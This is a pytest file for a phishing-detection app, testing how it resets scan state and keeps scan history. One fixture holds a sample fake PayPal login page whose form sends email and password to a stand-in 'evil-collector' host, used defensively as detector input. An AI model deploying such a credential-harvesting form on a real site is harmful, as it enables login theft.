"""Tests for Fresh Scan Reset behavior in PhishShield-X_Final (100% offline).

Covers:
1. Consecutive scans (Legitimate -> Phishing -> Legitimate) completely clear previous
   verdicts, risk scores, probabilities, TreeSHAP contributions, and feature filters.
2. Previous scan results are ALREADY cleared while the new scan is executing.
3. Failed scans (invalid URL ValueError and unexpected RuntimeError) never leave
   previous scan data in session state or rendered output.
4. Incomplete / Unable to Assess scans (timeout, HTTP 404, reserved IP) and
   Website Not Found (NXDOMAIN) scans never inherit prior scan metrics.
5. Historical Scan History records in SQLite remain fully preserved across all resets.
6. Model-version switch resets mismatched active scan state cleanly.
"""

from __future__ import annotations

from pathlib import Path
from unittest.mock import MagicMock

import dns.resolver
import pytest
from requests.exceptions import Timeout

import app as psx_app
from src.config import MODEL_V3_PATH
from src.history_store import HistoryStore
from src.model_loader import load_model_bundle


@pytest.fixture(scope="module")
def v3_bundle():
    return load_model_bundle(MODEL_V3_PATH)


def _mock_dns_ok(monkeypatch):
    r = MagicMock()
    r.resolve.return_value = MagicMock()
    monkeypatch.setattr(dns.resolver, "Resolver", lambda configure=True: r)


def _make_resp(url: str, html_body: str, status: int = 200):
    resp = MagicMock()
    resp.status_code = status
    resp.url = url
    resp.headers = {"Content-Type": "text/html; charset=utf-8"}
    resp.history = []
    resp.encoding = "utf-8"
    resp.apparent_encoding = "utf-8"
    resp.iter_content.return_value = [html_body.encode("utf-8")]
    resp.close.return_value = None
    return resp


LEGIT_HTML = (
    "<!doctype html><html><head>"
    "<title>AcmeDocs — Official Documentation</title>"
    "<meta name='description' content='Official AcmeDocs API reference.'>"
    "<meta name='viewport' content='width=device-width, initial-scale=1'>"
    "<link rel='icon' href='/favicon.ico'><link rel='stylesheet' href='/app.css'>"
    "<script src='/app.js'></script></head><body>"
    "<img src='/logo.png' alt='Logo'>"
    "<a href='/docs'>Docs</a><a href='/about'>About</a><a href='/contact'>Contact</a>"
    "<a href='https://github.com/acmedocs'>GitHub</a>"
    "<footer>&copy; 2026 AcmeDocs Inc. All rights reserved.</footer></body></html>"
)

PHISH_HTML = (
    "<!doctype html><html><head><title>PayPal Security Verify Login</title></head><body>"
    "<form action='https://evil-collector.example/steal.php' method='post'>"
    "<input type='text' name='email'><input type='password' name='password'>"
    "<input type='submit' value='Verify Now'></form>"
    "<img src='https://cdn-other.example/logo.png'>"
    "<a href='#'>Help</a><a href=''>Privacy</a></body></html>"
)


def _mock_http_router(monkeypatch, mapping: dict[str, tuple[str, int]]):
    def _fake_get(self, url, *a, **kw):
        s = str(url)
        if s.endswith("/robots.txt"):
            return _make_resp(s, "", 404)
        for prefix, (body, code) in mapping.items():
            if s.startswith(prefix):
                if isinstance(body, Exception):
                    raise body
                return _make_resp(prefix, body, code)
        return _make_resp(s, "", 404)

    monkeypatch.setattr("requests.Session.get", _fake_get)


def test_consecutive_scans_clear_state_mid_scan_and_preserve_history(tmp_path: Path, monkeypatch, v3_bundle):
    _mock_dns_ok(monkeypatch)
    store = HistoryStore(tmp_path / "consec.db")
    state: dict = {
        "feat_cat_filter_1": "Compromise & Risk",
        "feat_status_filter_1": "Unavailable",
        "feat_search_1": "ssl",
    }

    # Scan 1: Legitimate
    _mock_http_router(monkeypatch, {"https://www.acmedocs.org": (LEGIT_HTML, 200)})
    events1: list[tuple[float, str]] = []
    ext1, ar1, err1 = psx_app.execute_fresh_scan(
        "https://www.acmedocs.org",
        v3_bundle,
        store,
        state,
        progress_callback=lambda p, m: events1.append((p, m)),
    )
    assert err1 is None
    assert ar1 is not None and ar1.verdict == "Legitimate"
    assert state["last_scan_url"] == "https://www.acmedocs.org"
    seq1 = state["active_scan_seq"]
    assert events1[0][0] == 0.05 and events1[-1][0] == 1.0
    assert not any(k.startswith("feat_") for k in state)

    # Simulate user setting feature filters on Scan 1 before Scan 2
    state[f"feat_cat_filter_{seq1}"] = "HTML & Content"
    state[f"feat_status_filter_{seq1}"] = "Extracted"
    state[f"feat_search_{seq1}"] = "logo"

    # Scan 2: Phishing — verify previous Legitimate state is ALREADY wiped WHILE scanning!
    mid_scan_snapshots: list[dict] = []

    def _capture_mid(pct: float, msg: str) -> None:
        if 0.05 <= pct < 1.0:
            mid_scan_snapshots.append(
                {
                    "pct": pct,
                    "last_extraction": state.get("last_extraction"),
                    "last_assessment": state.get("last_assessment"),
                    "last_contribs": state.get("last_contribs"),
                    "last_base_logit": state.get("last_base_logit"),
                    "scan_in_progress": state.get("scan_in_progress"),
                    "active_scan_url": state.get("active_scan_url"),
                    "stale_filters": [k for k in state if k.startswith("feat_")],
                }
            )

    _mock_http_router(monkeypatch, {"https://paypal-login-check.xyz/verify": (PHISH_HTML, 200)})
    ext2, ar2, err2 = psx_app.execute_fresh_scan(
        "https://paypal-login-check.xyz/verify",
        v3_bundle,
        store,
        state,
        progress_callback=_capture_mid,
    )
    assert err2 is None
    assert mid_scan_snapshots, "Expected mid-scan progress snapshots"
    for snap in mid_scan_snapshots:
        assert snap["last_extraction"] is None
        assert snap["last_assessment"] is None
        assert snap["last_contribs"] is None
        assert snap["last_base_logit"] is None
        assert snap["scan_in_progress"] is True
        assert snap["active_scan_url"] == "https://paypal-login-check.xyz/verify"
        assert snap["stale_filters"] == []

    assert state["scan_in_progress"] is False
    assert state["active_scan_seq"] == seq1 + 1
    assert ext2 is not None and ext2.normalized_url == "https://paypal-login-check.xyz/verify"
    assert ar2 is not None and ar2.verdict == "Phishing"
    assert state["last_scan_url"] == "https://paypal-login-check.xyz/verify"
    assert state["last_extraction"].normalized_url != ext1.normalized_url

    # History DB preserves BOTH scans completely
    rows = store.get_scans(limit=10)
    assert len(rows) == 2
    urls = {r["url"] for r in rows}
    assert urls == {"https://www.acmedocs.org", "https://paypal-login-check.xyz/verify"}


def test_failed_scan_invalid_url_and_runtime_error_never_keep_previous_result(tmp_path: Path, monkeypatch, v3_bundle):
    _mock_dns_ok(monkeypatch)
    store = HistoryStore(tmp_path / "fail.db")
    state: dict = {}

    _mock_http_router(monkeypatch, {"https://www.acmedocs.org": (LEGIT_HTML, 200)})
    _, ar1, err1 = psx_app.execute_fresh_scan("https://www.acmedocs.org", v3_bundle, store, state)
    assert err1 is None and ar1 is not None and ar1.verdict == "Legitimate"
    seq1 = state["active_scan_seq"]

    # Invalid URL (ValueError) must wipe prior Legitimate scan completely
    ext_bad, ar_bad, err_bad = psx_app.execute_fresh_scan("not-a-valid-url://??", v3_bundle, store, state)
    assert ext_bad is None and ar_bad is None
    assert err_bad is not None and err_bad.startswith("Invalid URL:")
    assert state.get("last_extraction") is None
    assert state.get("last_assessment") is None
    assert state.get("last_contribs") is None
    assert state.get("last_base_logit") is None
    assert state["last_scan_error"] == err_bad
    assert state["active_scan_seq"] == seq1 + 1
    assert state["scan_in_progress"] is False

    # Re-seed with a valid scan, then simulate an unexpected RuntimeError
    _, ar_ok, _ = psx_app.execute_fresh_scan("https://www.acmedocs.org", v3_bundle, store, state)
    assert ar_ok is not None and ar_ok.verdict == "Legitimate"
    seq_ok = state["active_scan_seq"]

    def _boom(*a, **kw):
        raise RuntimeError("simulated parser crash")

    monkeypatch.setattr(psx_app, "extract_live_features", _boom)
    ext_crash, ar_crash, err_crash = psx_app.execute_fresh_scan("https://example.org", v3_bundle, store, state)
    assert ext_crash is None and ar_crash is None
    assert err_crash is not None and "simulated parser crash" in err_crash
    assert state.get("last_extraction") is None
    assert state.get("last_assessment") is None
    assert state.get("last_contribs") is None
    assert state.get("last_base_logit") is None
    assert state["active_scan_seq"] == seq_ok + 1
    assert state["scan_in_progress"] is False

    # Prior successful scans stay intact in SQLite
    assert len(store.get_scans(limit=10)) == 2


def test_incomplete_and_not_found_scans_never_inherit_previous_metrics(tmp_path: Path, monkeypatch, v3_bundle):
    _mock_dns_ok(monkeypatch)
    store = HistoryStore(tmp_path / "incomplete.db")
    state: dict = {}

    # Seed with Legitimate scan
    _mock_http_router(monkeypatch, {"https://www.acmedocs.org": (LEGIT_HTML, 200)})
    _, ar1, err1 = psx_app.execute_fresh_scan("https://www.acmedocs.org", v3_bundle, store, state)
    assert err1 is None and ar1 is not None and ar1.verdict == "Legitimate"
    assert ar1.risk_score is not None

    # Timeout -> Unable to Assess, zero prior score/probability/contribs
    monkeypatch.setattr("requests.Session.get", lambda self, *a, **kw: (_ for _ in ()).throw(Timeout("timed out")))
    ext_to, ar_to, err_to = psx_app.execute_fresh_scan("https://slow-host.example", v3_bundle, store, state)
    assert err_to is None
    assert ext_to is not None and ext_to.fetch_status == "timeout"
    assert ar_to is not None and ar_to.verdict == "Unable to Assess"
    assert ar_to.risk_score is None and ar_to.phishing_probability is None
    assert state["last_contribs"] is None and state["last_base_logit"] is None
    assert state["last_scan_url"] == "https://slow-host.example"

    # HTTP 404 -> Unable to Assess (page not found, domain reachable)
    _mock_http_router(monkeypatch, {"https://play.google.com/missing-404": ("<h1>404</h1>", 404)})
    ext_404, ar_404, err_404 = psx_app.execute_fresh_scan("https://play.google.com/missing-404", v3_bundle, store, state)
    assert err_404 is None
    assert ext_404 is not None and ext_404.fetch_status == "http_error" and ext_404.http_status == 404
    assert ar_404 is not None and ar_404.verdict == "Unable to Assess"
    assert ar_404.risk_score is None and ar_404.phishing_probability is None
    assert state["last_scan_url"] == "https://play.google.com/missing-404"

    # Reserved IP -> Unable to Assess (SSRF guard)
    ext_ip, ar_ip, err_ip = psx_app.execute_fresh_scan("http://192.0.2.10/login/verify?account=1", v3_bundle, store, state)
    assert err_ip is None
    assert ext_ip is not None and ext_ip.fetch_status == "reserved_ip"
    assert ar_ip is not None and ar_ip.verdict == "Unable to Assess"
    assert ar_ip.risk_score is None and ar_ip.phishing_probability is None

    # NXDOMAIN -> Website Not Found
    r = MagicMock()
    r.resolve.side_effect = dns.resolver.NXDOMAIN()
    monkeypatch.setattr(dns.resolver, "Resolver", lambda configure=True: r)
    ext_nx, ar_nx, err_nx = psx_app.execute_fresh_scan("https://nonexistent-domain.invalid", v3_bundle, store, state)
    assert err_nx is None
    assert ext_nx is not None and ext_nx.fetch_status == "nxdomain"
    assert ar_nx is not None and ar_nx.verdict == "Website Not Found"
    assert ar_nx.risk_score is None and ar_nx.phishing_probability is None

    # All 5 historical scan records preserved in DB
    rows = store.get_scans(limit=10)
    assert len(rows) == 5
    verdicts = {r["url"]: r["verdict"] for r in rows}
    assert verdicts == {
        "https://www.acmedocs.org": "Legitimate",
        "https://slow-host.example": "Unable to Assess",
        "https://play.google.com/missing-404": "Unable to Assess",
        "http://192.0.2.10/login/verify?account=1": "Unable to Assess",
        "https://nonexistent-domain.invalid": "Website Not Found",
    }


def test_reset_active_scan_state_clears_all_keys_and_increments_sequence():
    state: dict = {
        "active_scan_seq": 4,
        "last_extraction": object(),
        "last_assessment": object(),
        "last_contribs": [("TLD", 1.2, "com")],
        "last_base_logit": -0.5,
        "last_scan_error": "Invalid URL: old",
        "last_scan_url": "https://old.example",
        "last_scan_model": "v3",
        "feat_cat_filter_4": "URL & Lexical",
        "feat_status_filter_4": "Missing",
        "feat_search_4": "https",
        "hist_model_version": "Model V3 Only",
        "url_input": "https://new.example",
    }
    next_seq = psx_app.reset_active_scan_state(
        state,
        new_url="https://new.example",
        model_version="v2.1",
        scan_in_progress=True,
    )
    assert next_seq == 5
    assert state["active_scan_seq"] == 5
    assert state["scan_in_progress"] is True
    assert state["active_scan_url"] == "https://new.example"
    assert state["active_scan_model"] == "v2.1"
    for cleared in psx_app._ACTIVE_SCAN_STATE_KEYS:
        assert cleared not in state
    assert "feat_cat_filter_4" not in state
    assert "feat_status_filter_4" not in state
    assert "feat_search_4" not in state
    # Unrelated UI state (history filter and typed URL) stays intact
    assert state["hist_model_version"] == "Model V3 Only"
    assert state["url_input"] == "https://new.example"


def test_url_change_clears_previous_result_and_display_guard(tmp_path: Path, monkeypatch, v3_bundle):
    _mock_dns_ok(monkeypatch)
    _mock_http_router(monkeypatch, {"https://www.acmedocs.org": (LEGIT_HTML, 200)})
    store = HistoryStore(tmp_path / "url_change.db")
    state: dict = {"url_input": "acmedocs.org"}

    ext, ar, err = psx_app.execute_fresh_scan("acmedocs.org", v3_bundle, store, state)
    assert err is None and ext is not None and ar is not None
    # Matching raw OR normalized URL stays valid to display
    assert psx_app._url_matches_committed_scan("acmedocs.org", state) is True
    assert psx_app._url_matches_committed_scan(ext.normalized_url + "/", state) is True
    assert psx_app.is_scan_display_ready(state, "v3") is True
    # Wrong model version must NOT display stale result
    assert psx_app.is_scan_display_ready(state, "v2.1") is False

    # Changing URL invalidates previous result immediately
    assert psx_app._url_matches_committed_scan("https://www.wikipedia.org", state) is False
    psx_app.reset_active_scan_state(state)
    assert state.get("last_extraction") is None
    assert state.get("last_assessment") is None
    assert state.get("last_committed_seq") is None
    assert psx_app.is_scan_display_ready(state, "v3") is False


def test_duplicate_submission_blocked_and_stale_rapid_scan_discarded(tmp_path: Path, monkeypatch, v3_bundle):
    _mock_dns_ok(monkeypatch)
    store = HistoryStore(tmp_path / "rapid.db")
    state: dict = {}

    # 1) Same-URL duplicate while scan_in_progress is True must be ignored
    state["scan_in_progress"] = True
    state["active_scan_url"] = "https://www.acmedocs.org"
    state["active_scan_seq"] = 1
    e_dup, a_dup, err_dup = psx_app.execute_fresh_scan("https://www.acmedocs.org", v3_bundle, store, state)
    assert e_dup is None and a_dup is None and err_dup is None
    assert len(store.get_scans(limit=10)) == 0

    # 2) Rapid double-click debounce on same URL within dedupe window (unless is_retry=True)
    state["scan_in_progress"] = False
    _mock_http_router(monkeypatch, {"https://www.acmedocs.org": (LEGIT_HTML, 200)})
    _, ar_first, err_first = psx_app.execute_fresh_scan(
        "https://www.acmedocs.org", v3_bundle, store, state, dedupe_window_sec=5.0
    )
    assert err_first is None and ar_first is not None
    e_deb, a_deb, err_deb = psx_app.execute_fresh_scan(
        "https://www.acmedocs.org", v3_bundle, store, state, dedupe_window_sec=5.0
    )
    assert e_deb is None and a_deb is None and err_deb is None
    assert len(store.get_scans(limit=10)) == 1
    # Explicit Retry Scan bypasses double-click debounce
    _, ar_retry, err_retry = psx_app.execute_fresh_scan(
        "https://www.acmedocs.org", v3_bundle, store, state, dedupe_window_sec=5.0, is_retry=True
    )
    assert err_retry is None and ar_retry is not None
    assert len(store.get_scans(limit=10)) == 2

    # 3) Rapid URL change: Scan A starts, Scan B supersedes A and finishes first;
    #    late Scan A must NOT overwrite Scan B's state or save a stale DB row.
    orig_extract = psx_app.extract_live_features
    superseded_triggered = {"done": False}

    def _interleaved_extract(raw_url, *a, **kw):
        if "slow-a.example" in raw_url and not superseded_triggered["done"]:
            superseded_triggered["done"] = True
            _mock_http_router(monkeypatch, {"https://fast-b.example": (PHISH_HTML, 200)})
            ext_b, ar_b, err_b = psx_app.execute_fresh_scan("https://fast-b.example", v3_bundle, store, state)
            assert err_b is None and ext_b is not None and ar_b is not None and ar_b.verdict == "Phishing"
        return orig_extract(raw_url, *a, **kw)

    monkeypatch.setattr(psx_app, "extract_live_features", _interleaved_extract)
    _mock_http_router(monkeypatch, {"https://slow-a.example": (LEGIT_HTML, 200)})
    e_a, a_a, err_a = psx_app.execute_fresh_scan("https://slow-a.example", v3_bundle, store, state)
    assert e_a is None and a_a is None and err_a is None
    # State belongs exclusively to Scan B (fast-b.example)
    assert state["last_scan_url"] == "https://fast-b.example"
    assert state["last_assessment"].verdict == "Phishing"
    assert psx_app.is_scan_display_ready(state, "v3") is True
    # Only Scan B was saved (Scan A was aborted before store.add_scan)
    urls = [r["url"] for r in store.get_scans(limit=10)]
    assert "https://fast-b.example" in urls
    assert "https://slow-a.example" not in urls
